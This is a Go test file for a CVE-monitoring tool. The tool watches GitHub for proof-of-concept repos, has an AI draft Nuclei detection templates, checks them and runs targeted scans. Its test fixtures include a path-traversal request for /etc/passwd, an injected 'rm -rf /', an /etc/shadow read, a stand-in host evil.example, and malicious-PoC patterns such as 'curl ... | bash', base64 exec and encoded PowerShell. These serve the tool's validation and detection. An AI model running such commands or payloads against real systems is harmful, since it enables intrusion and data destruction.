package api

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/h0tak88r/AutoAR/internal/brain"
	"github.com/h0tak88r/AutoAR/internal/db"
	"github.com/h0tak88r/AutoAR/internal/scanner/tech"
)

// ── firehose ─────────────────────────────────────────────────────────────────

func TestCVEIDsIn(t *testing.T) {
	got := cveIDsIn("flvzx/cve-2026-50229 and CVE_2025_1234 plus CVE-2026-50229 again; cventas is not one")
	if strings.Join(got, ",") != "CVE-2026-50229,CVE-2025-1234" {
		t.Fatalf("got %v", got)
	}
}

func TestFirehoseEvaluate(t *testing.T) {
	now := time.Date(2026, 10, 18, 12, 0, 0, 0, time.UTC)
	repo := func(name string, stars int, age time.Duration, fork bool, owner string) cveRadarGHRepo {
		r := cveRadarGHRepo{FullName: name, HTMLURL: "https://github.com/" + name, Stars: stars, Fork: fork, CreatedAt: now.Add(-age)}
		r.Owner.Login = owner
		return r
	}
	cands := map[string]pocFirehoseCand{}
	items := []cveRadarGHRepo{
		repo("alice/CVE-2026-1001-poc", 0, time.Hour, false, "alice"),               // new, no star → candidate
		repo("bob/cve-2026-1002", 3, time.Hour, false, "bob"),                       // starred → confirmed
		repo("watchtowrlabs/x-CVE-2026-1003", 0, time.Hour, false, "watchtowrlabs"), // trusted → confirmed
		repo("carol/CVE-2026-1002-fork", 9, time.Hour, true, "carol"),               // fork → ignored
		repo("dave/scanner-tool", 5, time.Hour, false, "dave"),                      // no CVE id → ignored
	}
	hits, ageOuts := firehoseEvaluate(items, cands, now)
	if hits["CVE-2026-1002"] != "https://github.com/bob/cve-2026-1002" || hits["CVE-2026-1003"] == "" || hits["CVE-2026-1001"] != "" || len(ageOuts) != 0 {
		t.Fatalf("hits=%v ageOuts=%v", hits, ageOuts)
	}
	if _, ok := cands["alice/cve-2026-1001-poc"]; !ok || len(cands) != 1 {
		t.Fatalf("candidates: %+v", cands)
	}
	// Next cycle: the candidate earned a star → confirmed and dropped.
	items[0].Stars = 1
	hits, _ = firehoseEvaluate(items[:1], cands, now.Add(5*time.Minute))
	if hits["CVE-2026-1001"] == "" || len(cands) != 0 {
		t.Fatalf("starred candidate: hits=%v cands=%v", hits, cands)
	}
	// A candidate that left the window unconfirmed is handed back once it is
	// past the 24h age rule (the caller verifies the repo still exists).
	cands["eve/cve-2026-1004"] = pocFirehoseCand{Repo: "eve/CVE-2026-1004", URL: "https://github.com/eve/CVE-2026-1004",
		CVEs: []string{"CVE-2026-1004"}, CreatedAt: now.Add(-26 * time.Hour).Unix(), FirstSeen: now.Add(-26 * time.Hour).Unix()}
	_, ageOuts = firehoseEvaluate(nil, cands, now)
	if len(ageOuts) != 1 || ageOuts[0].CVEs[0] != "CVE-2026-1004" {
		t.Fatalf("ageOuts: %+v", ageOuts)
	}
	// Candidates past the TTL are forgotten.
	cands["old/cve-2026-1005"] = pocFirehoseCand{Repo: "old/x", CreatedAt: now.Add(-60 * time.Hour).Unix(), FirstSeen: now.Add(-60 * time.Hour).Unix()}
	firehoseEvaluate(nil, cands, now)
	if _, ok := cands["old/cve-2026-1005"]; ok {
		t.Fatal("expired candidate kept")
	}
}

func TestSplitFeedProof(t *testing.T) {
	for in, want := range map[string][2]string{
		"watchTowr blog: <https://labs.watchtowr.com/x/>": {"watchTowr blog", "https://labs.watchtowr.com/x/"},
		"GitHub PoC repo: <https://github.com/a/b>":       {"GitHub PoC repo", "https://github.com/a/b"},
		"https://github.com/a/b":                          {"feed", "https://github.com/a/b"},
	} {
		src, link := splitFeedProof(in)
		if src != want[0] || link != want[1] {
			t.Errorf("%q -> %q %q, want %v", in, src, link, want)
		}
	}
}

func TestPocLateVerdict(t *testing.T) {
	now := time.Now()
	never := func() (bool, error) { t.Fatal("first-PoC check must not run for a recent CVE"); return false, nil }
	if ok, _ := pocLateVerdict(now.Add(-10*24*time.Hour), now, never); !ok {
		t.Fatal("recent CVE should pass")
	}
	if ok, why := pocLateVerdict(now.Add(-400*24*time.Hour), now, func() (bool, error) { return false, nil }); ok || !strings.Contains(why, "already had") {
		t.Fatalf("old CVE with older PoCs: %v %q", ok, why)
	}
	if ok, _ := pocLateVerdict(now.Add(-400*24*time.Hour), now, func() (bool, error) { return true, nil }); !ok {
		t.Fatal("first public PoC of an old CVE should pass")
	}
	if ok, _ := pocLateVerdict(time.Time{}, now, func() (bool, error) { return false, errors.New("rate limited") }); ok {
		t.Fatal("unknown age + failed check must not alert")
	}
}

// ── AI template validation ───────────────────────────────────────────────────

const goodAITemplate = `id: whatever
info:
  name: Acme Portal - Path traversal (CVE-2026-4242)
  severity: high
  tags: acme,lfi
http:
  - method: GET
    path:
      - "{{BaseURL}}/download?file=../../../../etc/passwd"
    matchers-condition: and
    matchers:
      - type: status
        status: [200]
      - type: regex
        regex:
          - "root:.*:0:0:"
`

func TestPocdayNormalizeAITemplate(t *testing.T) {
	out, err := pocdayNormalizeAITemplate("```yaml\n"+goodAITemplate+"```", "CVE-2026-4242", "critical")
	if err != nil {
		t.Fatalf("good template rejected: %v", err)
	}
	for _, want := range []string{"id: cve-2026-4242-autoar-ai", "author: autoar-ai", "severity: critical", "cve-2026-4242", "autoar-ai", "cve-id: CVE-2026-4242"} {
		if !strings.Contains(out, want) {
			t.Errorf("normalized template lacks %q:\n%s", want, out)
		}
	}
	bad := map[string]string{
		"code protocol":     "id: x\ninfo: {name: x}\ncode:\n  - engine: [sh]\n    source: id\n",
		"fixed destination": strings.Replace(goodAITemplate, "{{BaseURL}}/download", "https://evil.example/download", 1),
		"DELETE method":     strings.Replace(goodAITemplate, "method: GET", "method: DELETE", 1),
		"status only":       "id: x\ninfo: {name: x}\nhttp:\n  - method: GET\n    path: [\"{{BaseURL}}/\"]\n    matchers:\n      - type: status\n        status: [200]\n",
		"generic word":      "id: x\ninfo: {name: x}\nhttp:\n  - method: GET\n    path: [\"{{BaseURL}}/\"]\n    matchers:\n      - type: word\n        words: [\"html\"]\n",
		"destructive":       strings.Replace(goodAITemplate, "etc/passwd", "etc/passwd;rm -rf /", 1),
		"secret read":       strings.Replace(goodAITemplate, "etc/passwd", "etc/shadow", 1),
		"fuzzing":           strings.Replace(goodAITemplate, "    matchers-condition: and", "    fuzzing:\n      - part: query\n    matchers-condition: and", 1),
		"raw without host":  "id: x\ninfo: {name: x}\nhttp:\n  - raw:\n      - |\n        GET /x HTTP/1.1\n        Host: example.com\n    matchers:\n      - type: word\n        words: [\"vulnerable-marker\"]\n",
		"network section":   goodAITemplate + "network:\n  - host: [\"{{Hostname}}\"]\n",
		"no matchers":       "id: x\ninfo: {name: x}\nhttp:\n  - method: GET\n    path: [\"{{BaseURL}}/\"]\n",
	}
	for name, tpl := range bad {
		if _, err := pocdayNormalizeAITemplate(tpl, "CVE-2026-4242", "high"); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	// A raw request aimed at the scanned host with an interactsh matcher is fine.
	oob := "id: x\ninfo: {name: x}\nhttp:\n  - raw:\n      - |\n        POST /api/fetch HTTP/1.1\n        Host: {{Hostname}}\n\n        url=http://{{interactsh-url}}\n    matchers:\n      - type: word\n        part: interactsh_protocol\n        words: [\"http\"]\n"
	if _, err := pocdayNormalizeAITemplate(oob, "CVE-2026-4242", "high"); err != nil {
		t.Errorf("interactsh raw template rejected: %v", err)
	}
}

func TestPocdaySuspiciousReason(t *testing.T) {
	if why := pocdaySuspiciousReason("import requests\nrequests.get(url + '/x')", "# PoC\nusage: python poc.py URL", 2, 0); why != "" {
		t.Fatalf("plain PoC flagged: %s", why)
	}
	for name, c := range map[string]struct {
		text, readme string
		code, bin    int
	}{
		"exec b64":      {"exec(base64.b64decode('aGk='))", "", 1, 0},
		"blob":          {strings.Repeat("QUJD", 300), "", 1, 0},
		"curl pipe":     {"os.system('curl -s http://x/a.sh | bash')", "", 1, 0},
		"download lure": {"", "Download the exploit from https://mega.nz/file/abc", 0, 0},
		"binary only":   {"", "# exploit", 0, 1},
		"powershell":    {"powershell -enc SQBFAFgA", "", 1, 0},
	} {
		if pocdaySuspiciousReason(c.text, c.readme, c.code, c.bin) == "" {
			t.Errorf("%s: not flagged", name)
		}
	}
}

func TestPocdayRankFiles(t *testing.T) {
	paths := []string{"README.md", "docs/README.md", "requirements.txt", "exploit_cve-2026-4242.py", "utils/helpers.py",
		"node_modules/x/index.js", "payload.zip", "tests/test_poc.py", "scan.go"}
	readme, picks, code, bin := pocdayRankFiles(paths, map[string]int{}, "CVE-2026-4242")
	if readme != "README.md" || bin != 1 || code != 4 {
		t.Fatalf("readme=%s code=%d bin=%d", readme, code, bin)
	}
	if picks[0] != "exploit_cve-2026-4242.py" || len(picks) > pocdayMaxRepoFiles {
		t.Fatalf("picks: %v", picks)
	}
	for _, p := range picks {
		if strings.HasPrefix(p, "node_modules/") || strings.HasPrefix(p, "tests/") {
			t.Fatalf("skipped dir picked: %v", picks)
		}
	}
}

func TestPocdayWriteTemplateRepairsOnce(t *testing.T) {
	withTestSQLite(t)
	origC, origCheck := pocdayComplete, pocdayCompileCheck
	t.Cleanup(func() { pocdayComplete, pocdayCompileCheck = origC, origCheck })
	pocdayCompileCheck = func(context.Context, string) error { return nil }
	calls := 0
	pocdayComplete = func(_ context.Context, system, user string, opt brain.Options) (string, error) {
		calls++
		if !opt.JSON || opt.Feature != "pocday" || !strings.Contains(system, "UNTRUSTED DATA") || !strings.Contains(user, "<poc_source") {
			t.Fatalf("prompt/options wrong: %+v", opt)
		}
		if calls == 1 { // status-only: must be rejected and repaired
			return `{"actionable":true,"reason":"r","product":"Acme Portal","keywords":["acme portal","login"],"severity":"high","template":"id: x\ninfo: {name: x}\nhttp:\n  - method: GET\n    path: [\"{{BaseURL}}/\"]\n    matchers:\n      - type: status\n        status: [200]\n"}`, nil
		}
		if !strings.Contains(user, "previous template was rejected") {
			t.Fatal("repair prompt must carry the rejection")
		}
		b, _ := json.Marshal(map[string]any{"actionable": true, "reason": "file read", "product": "Acme Portal",
			"keywords": []string{"acme portal", "login"}, "severity": "high", "template": goodAITemplate})
		return "```json\n" + string(b) + "\n```", nil
	}
	rec := &db.CVERecord{CVEID: "CVE-2026-4242", CVSSScore: 8.6, Description: "path traversal in Acme Portal"}
	res, err := pocdayWriteTemplate(context.Background(), rec, []pocdaySource{{URL: "https://github.com/a/b", Kind: "repo", Text: "poc"}})
	if err != nil || calls != 2 || !res.Draft.Actionable || !strings.Contains(res.YAML, "cve-2026-4242-autoar-ai") {
		t.Fatalf("calls=%d err=%v res=%+v", calls, err, res)
	}
	if strings.Join(res.Keywords, ",") != "acme portal" {
		t.Fatalf("keywords must drop generic words: %v", res.Keywords)
	}
	// Not actionable: no template, nil error.
	pocdayComplete = func(context.Context, string, string, brain.Options) (string, error) {
		return `{"actionable":false,"reason":"needs an admin session","template":""}`, nil
	}
	res, err = pocdayWriteTemplate(context.Background(), rec, nil)
	if err != nil || res.Draft.Actionable || res.YAML != "" {
		t.Fatalf("not actionable: %+v %v", res, err)
	}
}

func TestPocdaySafeFetchRefusals(t *testing.T) {
	withTestSQLite(t)
	for _, u := range []string{"http://labs.watchtowr.com/x", "https://evil.example/x", "https://127.0.0.1/x", "file:///etc/passwd"} {
		if _, err := pocdaySafeFetch(u); err == nil {
			t.Errorf("%s fetched", u)
		}
	}
	for ip, want := range map[string]bool{"8.8.8.8": true, "10.1.2.3": false, "127.0.0.1": false, "169.254.169.254": false, "100.64.1.1": false, "::1": false, "fd00::1": false} {
		if got := pocdayPublicIP(net.ParseIP(ip)); got != want {
			t.Errorf("public(%s) = %v", ip, got)
		}
	}
}

// ── orchestrator ─────────────────────────────────────────────────────────────

type pocdayFakes struct {
	mu       sync.Mutex
	notes    []string
	passSpec *targetedPassSpec
	requeued []string
	allowAI  []bool
}

func setupPocday(t *testing.T, tpl *pocdayTemplate, note string, hosts []db.FingerprintHost, matches int) *pocdayFakes {
	t.Helper()
	withTestSQLite(t)
	// These tests cover the pipeline itself; the human-approval gate (on by
	// default) has its own tests in pocday_approval_test.go.
	t.Setenv("CVE_SCAN_APPROVAL", "off")
	f := &pocdayFakes{}
	oResolve, oMatch, oPass, oNotify, oRequeue := pocdayResolveFn, pocdayMatchFn, runTargetedPassFn, pocdayNotify, pocdayRequeueFn
	t.Cleanup(func() {
		pocdayResolveFn, pocdayMatchFn, runTargetedPassFn, pocdayNotify, pocdayRequeueFn = oResolve, oMatch, oPass, oNotify, oRequeue
	})
	pocdayResolveFn = func(_ *db.CVERecord, allowAI bool) (*pocdayTemplate, string, string) {
		f.mu.Lock()
		f.allowAI = append(f.allowAI, allowAI)
		f.mu.Unlock()
		ai := ""
		if strings.Contains(note, "not auto-detectable") {
			ai = "declined"
		}
		return tpl, note, ai
	}
	pocdayMatchFn = func(kws []string, limit int) ([]db.FingerprintHost, int, error) { return hosts, len(hosts) + 5, nil }
	runTargetedPassFn = func(s targetedPassSpec) targetedPassResult {
		f.mu.Lock()
		f.passSpec = &s
		f.mu.Unlock()
		res := targetedPassResult{ScanID: s.ScanID, Ran: true}
		for i := 0; i < matches; i++ {
			res.Matches = append(res.Matches, raceMatch{TemplateID: s.CVE, Matched: s.Hosts[0], Severity: "high"})
		}
		return res
	}
	pocdayNotify = func(m string) { f.mu.Lock(); f.notes = append(f.notes, m); f.mu.Unlock() }
	pocdayRequeueFn = func(cve, reason string, force bool) bool {
		f.requeued = append(f.requeued, cve+":"+reason)
		return true
	}
	return f
}

func trackCVE(t *testing.T, id, av string, cvss float64) {
	t.Helper()
	if err := db.UpsertCVE(db.CVERecord{CVEID: id, Description: "test", CVSSScore: cvss, AttackVector: av, FirstSeenAt: time.Now().Unix()}); err != nil {
		t.Fatal(err)
	}
	if err := db.MarkCVEPoC(id, cvss, "github", "https://github.com/a/"+id, time.Now().Add(-90*time.Minute).Unix()); err != nil {
		t.Fatal(err)
	}
}

func TestPocdayProcessOfficialTemplateRun(t *testing.T) {
	tpl := &pocdayTemplate{Source: "github-pr", T: pdcpTemplate{ID: "CVE-2026-5001", Raw: goodAITemplate, Tags: []string{"cve", "cve2026", "zoneminder", "sqli", "kev"}}, Path: "/tmp/x.yaml"}
	f := setupPocday(t, tpl, "", []db.FingerprintHost{{Subdomain: "zm.acme.com", URL: "https://zm.acme.com", Via: "title:zoneminder"}}, 1)
	trackCVE(t, "CVE-2026-5001", "Network", 9.1)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5001", Reason: "test"})
	run, _ := db.GetPocdayRun("CVE-2026-5001")
	if run == nil || run.Status != pocdayDone || run.Hits != 1 || run.Hosts != 1 || run.HostsMatched != 6 || !run.SweepPending || run.TemplateSource != "github-pr" {
		t.Fatalf("run: %+v", run)
	}
	if run.Keywords != "zoneminder" {
		t.Fatalf("keywords must be the product only: %q", run.Keywords)
	}
	if f.passSpec == nil || f.passSpec.Hosts[0] != "https://zm.acme.com" || f.passSpec.Raw == "" || f.passSpec.Timeout != pocdayPassTimeout {
		t.Fatalf("pass spec: %+v", f.passSpec)
	}
	if len(f.notes) != 2 || !strings.Contains(f.notes[0], "targeted pass on **1** host(s) (first 1 of 6 matches)") || !strings.Contains(f.notes[1], "**1** hit(s)") {
		t.Fatalf("notifications: %v", f.notes)
	}
	if rec, _ := db.GetCVE("CVE-2026-5001"); rec.TemplateStatus != "pr" || !rec.Scanned {
		t.Fatalf("cve row: %+v", rec)
	}
	// A finished CVE is not raced again unless forced.
	f.passSpec = nil
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5001"})
	if f.passSpec != nil {
		t.Fatal("done run re-ran without force")
	}
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5001", Force: true})
	if f.passSpec == nil {
		t.Fatal("forced run did not run")
	}
}

func TestPocdayProcessGatesAndDeadEnds(t *testing.T) {
	f := setupPocday(t, nil, "PDCP: none; GitHub: none; AI: not auto-detectable — needs auth", nil, 0)
	trackCVE(t, "CVE-2026-5002", "Local", 9.8)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5002"})
	if run, _ := db.GetPocdayRun("CVE-2026-5002"); run.Status != pocdaySkipped || !strings.Contains(run.Note, "Local") {
		t.Fatalf("local AV must be skipped: %+v", run)
	}
	trackCVE(t, "CVE-2026-5003", "Network", 9.8)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5003"})
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5003"})
	run, _ := db.GetPocdayRun("CVE-2026-5003")
	if run.Status != pocdayNoTemplate || run.Attempts != 2 || !strings.Contains(run.Note, "needs auth") || !run.AIDeclined {
		t.Fatalf("no template: %+v", run)
	}
	if len(f.notes) != 1 { // announced once, not on every retry
		t.Fatalf("no-template notifications: %v", f.notes)
	}
	// The model declined on the first attempt: the retry must not ask it again,
	// a forced re-run must.
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5003", Force: true})
	if fmt.Sprint(f.allowAI) != "[true false true]" {
		t.Fatalf("allowAI per attempt = %v, want [true false true]", f.allowAI)
	}
	pocdayResolveFn = func(*db.CVERecord, bool) (*pocdayTemplate, string, string) {
		return nil, "suspicious: README points to a file-hosting download", ""
	}
	trackCVE(t, "CVE-2026-5004", "Network", 9.8)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5004"})
	if run, _ := db.GetPocdayRun("CVE-2026-5004"); run.Status != pocdaySuspicious {
		t.Fatalf("suspicious: %+v", run)
	}
	// AI template, but no fingerprinted host: no sweep (AI templates never
	// sweep the corpus), status no_hosts.
	pocdayResolveFn = func(*db.CVERecord, bool) (*pocdayTemplate, string, string) {
		return &pocdayTemplate{Source: "ai", Keywords: []string{"acmeportal"}, T: pdcpTemplate{ID: "cve-2026-5005-autoar-ai", Raw: goodAITemplate}}, "", "used"
	}
	trackCVE(t, "CVE-2026-5005", "Network", 9.8)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5005"})
	if run, _ := db.GetPocdayRun("CVE-2026-5005"); run.Status != pocdayNoHosts || run.SweepPending || run.AITried != 1 {
		t.Fatalf("ai no hosts: %+v", run)
	}
	n := len(f.notes)
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5005"}) // retry, still no hosts
	if len(f.notes) != n {
		t.Fatalf("a repeated no-hosts result must not re-notify: %v", f.notes[n:])
	}
}

func TestPocdayRetryReusesStoredAITemplate(t *testing.T) {
	f := setupPocday(t, nil, "PDCP: none; GitHub: none", []db.FingerprintHost{{Subdomain: "portal.acme.com", URL: "https://portal.acme.com"}}, 0)
	trackCVE(t, "CVE-2026-5006", "Network", 9.8)
	path, _, err := pocdayStageAITemplate("CVE-2026-5006", goodAITemplate)
	if err != nil {
		t.Fatal(err)
	}
	if err := db.SavePocdayRun(&db.PocdayRun{CVEID: "CVE-2026-5006", Status: pocdayNoHosts, TemplateSource: "ai",
		TemplatePath: path, Keywords: "acmeportal", AITried: 1, Attempts: 1, QueuedAt: time.Now().Unix()}); err != nil {
		t.Fatal(err)
	}
	pocdayProcess(pocdayJob{CVE: "CVE-2026-5006", Reason: "retry: more hosts fingerprinted"})
	run, _ := db.GetPocdayRun("CVE-2026-5006")
	if fmt.Sprint(f.allowAI) != "[false]" {
		t.Fatalf("the model must not be asked again on a retry: allowAI=%v", f.allowAI)
	}
	if run.Status != pocdayDone || run.TemplateSource != "ai" || run.AITried != 1 || f.passSpec == nil ||
		!strings.Contains(f.passSpec.Raw, "Acme Portal") || f.passSpec.Hosts[0] != "https://portal.acme.com" {
		t.Fatalf("stored AI template not reused: run=%+v spec=%+v", run, f.passSpec)
	}
}

func TestPocdayMaintainRequeues(t *testing.T) {
	f := setupPocday(t, nil, "", nil, 0)
	now := time.Now().UTC()
	old := now.Add(-time.Hour).Unix()
	for _, r := range []*db.PocdayRun{
		{CVEID: "CVE-2026-6001", Status: pocdayNoTemplate, QueuedAt: old, Attempts: 1},                             // retry due
		{CVEID: "CVE-2026-6002", Status: pocdayNoTemplate, QueuedAt: now.Add(-80 * time.Hour).Unix(), Attempts: 1}, // past 72h
		{CVEID: "CVE-2026-6003", Status: pocdayNoTemplate, QueuedAt: old, Attempts: pocdayMaxAttempts},             // gave up
		{CVEID: "CVE-2026-6004", Status: pocdayDone, QueuedAt: old},
		{CVEID: "CVE-2026-6005", Status: pocdayQueued, QueuedAt: old}, // lost on restart
	} {
		if err := db.SavePocdayRun(r); err != nil {
			t.Fatal(err)
		}
	}
	// SavePocdayRun stamps updated_at=now; age the retry candidates.
	orig := pocdayNow
	t.Cleanup(func() { pocdayNow = orig })
	pocdayNow = func() time.Time { return now.Add(45 * time.Minute) }
	pocdayMaintain()
	got := strings.Join(f.requeued, " ")
	if !strings.Contains(got, "CVE-2026-6001:retry") || !strings.Contains(got, "CVE-2026-6005:resumed") ||
		strings.Contains(got, "6002") || strings.Contains(got, "6003") || strings.Contains(got, "6004") {
		t.Fatalf("requeued: %v", f.requeued)
	}
}

func TestPocdayRetryDelay(t *testing.T) {
	var got []string
	for a := 1; a <= 8; a++ {
		got = append(got, pocdayRetryDelay(a).String())
	}
	if strings.Join(got, " ") != "30m0s 1h0m0s 2h0m0s 4h0m0s 8h0m0s 12h0m0s 12h0m0s 12h0m0s" {
		t.Fatalf("backoff: %v", got)
	}
}

func TestPocdayKeywords(t *testing.T) {
	tpl := &pocdayTemplate{Keywords: []string{"Countly", "countly server"}, T: pdcpTemplate{Tags: []string{"cve", "cve2026", "countly", "rce", "intrusive", "kev", "autoar-ai"}}}
	if got := strings.Join(pocdayKeywords(tpl), ","); got != "countly,countly server" {
		t.Fatalf("got %q", got)
	}
}

func TestPocdayEnqueueDedupes(t *testing.T) {
	withTestSQLite(t)
	t.Setenv("POCDAY", "off")
	if pocdayEnqueue("CVE-2026-7001", "x", false) {
		t.Fatal("POCDAY=off must not queue")
	}
	t.Setenv("POCDAY", "")
	if pocdayEnqueue("not-a-cve", "x", false) {
		t.Fatal("garbage id queued")
	}
}

// ── GitHub template source ───────────────────────────────────────────────────

func TestGithubTemplatesForCVEFromPR(t *testing.T) {
	withTestSQLite(t)
	const cve = "CVE-2026-52715"
	prYAML := strings.Replace(goodAITemplate, "id: whatever", "id: "+cve, 1)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case strings.HasPrefix(r.URL.Path, "/search/issues"):
			if !strings.Contains(r.URL.Query().Get("q"), cve) {
				t.Errorf("search query: %s", r.URL.Query().Get("q"))
			}
			fmt.Fprint(w, `{"items":[{"number":9,"state":"closed","pull_request":{"merged_at":null}},{"number":17441,"state":"open","pull_request":{"merged_at":null}}]}`)
		case r.URL.Path == "/repo/pulls/17441/files":
			fmt.Fprint(w, `[{"filename":"README.md","status":"modified","raw_url":"https://github.com/x/raw/readme"},
				{"filename":"http/cves/2026/CVE-2026-52715.yaml","status":"added","raw_url":"https://github.com/projectdiscovery/nuclei-templates/raw/abc/http/cves/2026/CVE-2026-52715.yaml"}]`)
		case r.URL.Path == "/repo/pulls/9/files":
			t.Error("a closed, unmerged PR must be skipped")
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	oRaw, oAPI, oSearch, oFetch := nucleiTplRawBase, nucleiTplRepoAPI, githubSearchIssuesURL, githubRawFetch
	t.Cleanup(func() {
		nucleiTplRawBase, nucleiTplRepoAPI, githubSearchIssuesURL, githubRawFetch = oRaw, oAPI, oSearch, oFetch
	})
	nucleiTplRawBase, nucleiTplRepoAPI, githubSearchIssuesURL = "https://raw.invalid/main", srv.URL+"/repo", srv.URL+"/search/issues"
	githubRawFetch = func(u string) ([]byte, error) {
		if strings.HasSuffix(u, "CVE-2026-52715.yaml") && strings.Contains(u, "/raw/abc/") {
			return []byte(prYAML), nil
		}
		return nil, errors.New("404")
	}
	tpls, err := githubTemplatesForCVE(cve)
	if err != nil || len(tpls) != 1 || tpls[0].ID != cve || tpls[0].merged() || tpls[0].Severity != "high" {
		t.Fatalf("templates: %+v %v", tpls, err)
	}
	if pick := pocScanPickTemplate(tpls); pick == nil {
		t.Fatal("the PR template should be runnable")
	}
}

// ── MCP + launcher ───────────────────────────────────────────────────────────

func TestMCPRunScanNucleiHostsAndSweepGuard(t *testing.T) {
	withTestSQLite(t)
	var got []any
	orig := mcpLaunchTargeted
	t.Cleanup(func() { mcpLaunchTargeted = orig })
	mcpLaunchTargeted = func(tpl, hosts string, max int, name, actor string) (string, string, error) {
		got = []any{tpl, hosts, max, name, actor}
		return "scan-x", "targeted", nil
	}
	mcpOK(t, mcpCallTool("run_scan", map[string]any{"type": "nuclei", "template": "id: x", "hosts": "zoneminder, zm", "max_hosts": float64(300), "name": "ZM"}))
	if fmt.Sprint(got) != "[id: x zoneminder, zm 300 ZM mcp]" {
		t.Fatalf("launcher args: %v", got)
	}
	globalSweepActive.Add(1)
	t.Cleanup(func() { globalSweepActive.Add(-1) })
	res := mcpCallTool("run_scan", map[string]any{"type": "nuclei", "template": "id: x"})
	text := res["content"].([]map[string]any)[0]["text"].(string)
	if res["isError"] != true || !strings.Contains(text, "hosts=") || !strings.Contains(text, "queue=true") {
		t.Fatalf("busy guard: %v %s", res["isError"], text)
	}
}

func TestLaunchTargetedNuclei(t *testing.T) {
	withTestSQLite(t)
	if err := db.InsertSubdomain("acme.com", "zm.acme.com", true, "", "https://zm.acme.com", 0, 200); err != nil {
		t.Fatal(err)
	}
	bl, _ := db.FingerprintBacklog(5)
	if err := db.SaveFingerprints([]db.FingerprintResult{{ID: bl[0].ID, Title: "ZM - Login", Techs: "ZoneMinder"}}); err != nil {
		t.Fatal(err)
	}
	done := make(chan targetedPassSpec, 1)
	orig := runTargetedPassFn
	t.Cleanup(func() { runTargetedPassFn = orig })
	runTargetedPassFn = func(s targetedPassSpec) targetedPassResult { done <- s; return targetedPassResult{Ran: true} }
	id, msg, err := launchTargetedNuclei(goodAITemplate, "zoneminder", 0, "", "mcp")
	if err != nil || id == "" || !strings.Contains(msg, "1 host") {
		t.Fatalf("launch: %s %s %v", id, msg, err)
	}
	s := <-done
	if s.Hosts[0] != "https://zm.acme.com" || s.Raw == "" || s.Actor != "mcp" || s.Name == "" {
		t.Fatalf("spec: %+v", s)
	}
	if _, _, err := launchTargetedNuclei(goodAITemplate, "nothingmatches", 0, "", "mcp"); err == nil {
		t.Fatal("no match must error")
	}
	unsafe := "id: x\ninfo: {name: x}\ncode:\n  - engine: [sh]\n    source: id\n"
	if _, _, err := launchTargetedNuclei(unsafe, "zoneminder", 0, "", "mcp"); err == nil {
		t.Fatal("unsafe raw template accepted")
	}
}

func TestMCPPocdayTools(t *testing.T) {
	withTestSQLite(t)
	out := mcpOK(t, mcpCallTool("pocday_status", map[string]any{}))
	for _, k := range []string{`"fingerprints"`, `"firehose"`, `"metrics"`, `"ai_budget"`} {
		if !strings.Contains(out, k) {
			t.Fatalf("pocday_status lacks %s: %.300s", k, out)
		}
	}
	if res := mcpCallTool("pocday_run", map[string]any{"cve": "CVE-2026-0000"}); res["isError"] != true {
		t.Fatal("untracked CVE must error")
	}
	if res := mcpCallTool("ai_template", map[string]any{"cve": "nope"}); res["isError"] != true {
		t.Fatal("bad id must error")
	}
}

// ── fingerprint backfill ─────────────────────────────────────────────────────

func TestFingerprintBackfillBatch(t *testing.T) {
	withTestSQLite(t)
	for _, h := range []string{"a.acme.com", "b.acme.com"} {
		if err := db.InsertSubdomain("acme.com", h, true, "", "https://"+h, 0, 200); err != nil {
			t.Fatal(err)
		}
	}
	orig := fpProbe
	t.Cleanup(func() { fpProbe = orig })
	fpProbe = func(in []string, _ tech.FingerprintOptions) ([]tech.Fingerprint, error) {
		return nil, errors.New("httpx exploded")
	}
	if n := fingerprintBackfillBatch(); n != 0 {
		t.Fatalf("a failed probe must not consume the batch (n=%d)", n)
	}
	if bl, _ := db.FingerprintBacklog(5); len(bl) != 2 {
		t.Fatalf("batch must stay in the backlog: %d", len(bl))
	}
	fpProbe = func(in []string, _ tech.FingerprintOptions) ([]tech.Fingerprint, error) {
		return []tech.Fingerprint{{Input: "https://a.acme.com/", Title: "Grafana", Techs: []string{"Grafana"}, Server: "nginx"}}, nil
	}
	if n := fingerprintBackfillBatch(); n != 2 {
		t.Fatalf("n=%d", n)
	}
	cov, _ := db.FingerprintCoverage()
	if cov.Fingerprinted != 2 || cov.WithTech != 1 {
		t.Fatalf("coverage: %+v", cov)
	}
	if hosts, _, _ := db.MatchHostsByFingerprint([]string{"grafana"}, 5); len(hosts) != 1 || hosts[0].Subdomain != "a.acme.com" {
		t.Fatalf("match: %+v", hosts)
	}
	if s := fingerprintBackfillSnapshot(); s.Probed < 2 || s.Answered < 1 {
		t.Fatalf("stats: %+v", s)
	}
}

// ── link classification + source gathering ───────────────────────────────────

func TestPocdayLinkClasses(t *testing.T) {
	for link, want := range map[string]string{
		"https://github.com/a/b":     "repo",
		"https://github.com/a/b/":    "repo",
		"https://github.com/a/b.git": "repo",
		"https://github.com/Countly/countly-server/releases/tag/24.05.50":                          "release",
		"https://github.com/hestiacp/hestiacp/blob/1.10.4/web/add/cron/index.php#L11-L70":          "blob",
		"https://github.com/vulhub/vulhub/tree/master/zoneminder/CVE-2026-1":                       "tree",
		"https://github.com/ZoneMinder/zoneminder/commit/548ed87d47a49c17b4c842f6fee8a08660deb427": "commit",
		"https://github.com/a/b/issues/3":                                                          "other",
	} {
		got := "other"
		switch {
		case ghCommitLinkRE.MatchString(link):
			got = "commit"
		case ghBlobLinkRE.MatchString(link):
			got = "blob"
		case ghReleaseLinkRE.MatchString(link):
			got = "release"
		case ghTreeLinkRE.MatchString(link):
			got = "tree"
		case ghRepoLinkRE.MatchString(link):
			got = "repo"
		}
		if got != want {
			t.Errorf("%s: %s, want %s", link, got, want)
		}
	}
